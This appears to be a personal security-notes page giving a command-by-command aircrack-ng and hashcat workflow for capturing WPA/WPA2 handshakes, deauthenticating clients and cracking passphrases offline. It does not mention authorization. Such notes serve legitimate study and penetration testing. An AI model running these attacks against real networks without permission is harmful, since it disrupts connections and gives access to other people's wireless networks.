---
title: "Wi-Fi Hacking"
created: 2026-03-11
updated: 2026-12-24
type: technique
tags: [linux, technique, wireless]
---

Practical aircrack-ng workflow for WPA/WPA2-Personal: capture a 4-way handshake or a PMKID, then crack the passphrase offline. The protocol isn't broken, so success depends on the passphrase being guessable. WPA3-Personal (SAE) can't be attacked this way. Concepts are in [[Wi-Fi Attacks]].

You need an adapter that supports monitor mode and injection, on the band the target uses.

## 1. Monitor Mode

```bash
sudo airmon-ng check kill          # stops NetworkManager and wpa_supplicant, which interfere
sudo rfkill unblock wifi           # if the card is soft-blocked
sudo airmon-ng start wlan0
iw dev                             # look for "type monitor"
```

The monitor interface is often renamed to `wlan0mon`. Use the name `iw dev` shows in every command below. If the card doesn't come up, unplug and replug the USB adapter.

## 2. Find the Target

```bash
sudo airodump-ng wlan0mon                 # 2.4 GHz
sudo airodump-ng --band a wlan0mon        # 5 GHz
sudo airodump-ng -d <BSSID> wlan0mon      # one access point only
```

`ENC`, `CIPHER` and `AUTH` tell you what you are up against. `PSK` is crackable offline, `SAE` isn't, `MGT` is Enterprise.

## 3. Capture the Handshake

```bash
sudo airodump-ng -c <channel> --bssid <BSSID> -w capture wlan0mon
```

Wait for a client to connect, or disconnect one from another terminal so it reconnects:

```bash
sudo aireplay-ng --deauth 5 -a <BSSID> -c <client MAC> wlan0mon
```

`airodump-ng` prints `WPA handshake: <BSSID>` in the top line when it has one. In Wireshark, filter on `eapol` to see the four messages. If the client ignores the deauth, the network uses Protected Management Frames.

## 4. Crack It

```bash
aircrack-ng -w /usr/share/wordlists/rockyou.txt -b <BSSID> capture-01.cap
```

Much faster on a GPU:

```bash
hcxpcapngtool -o hash.22000 capture-01.cap
hashcat -m 22000 hash.22000 /usr/share/wordlists/rockyou.txt
```

A WPA passphrase has 8 to 63 characters, so drop shorter words from the list. Default router passwords often follow a pattern that a mask attack covers (see [[Hashcat]]).

## 5. Back to Normal

```bash
sudo airmon-ng stop wlan0mon
sudo systemctl restart NetworkManager
```

If the network manager is still stuck, restart `wpa_supplicant` too. Reinstalling the packages is the last resort, and needs another way online:

```bash
sudo systemctl restart wpa_supplicant
sudo apt-get install --reinstall network-manager wpasupplicant isc-dhcp-client
```

## Related Notes

- [[Wi-Fi Attacks]] — the attacks and their defences
- [[Wi-Fi Security Protocols]] — what each protocol protects
- [[Hashcat]] — rules and masks for the cracking step

## References

- [Aircrack-ng: source and manual pages](https://github.com/aircrack-ng/aircrack-ng)
- [hashcat wiki: cracking WPA/WPA2](https://hashcat.net/wiki/doku.php?id=cracking_wpawpa2)
- [hashcat forum: new attack on WPA/WPA2 using PMKID](https://hashcat.net/forum/thread-7717.html)
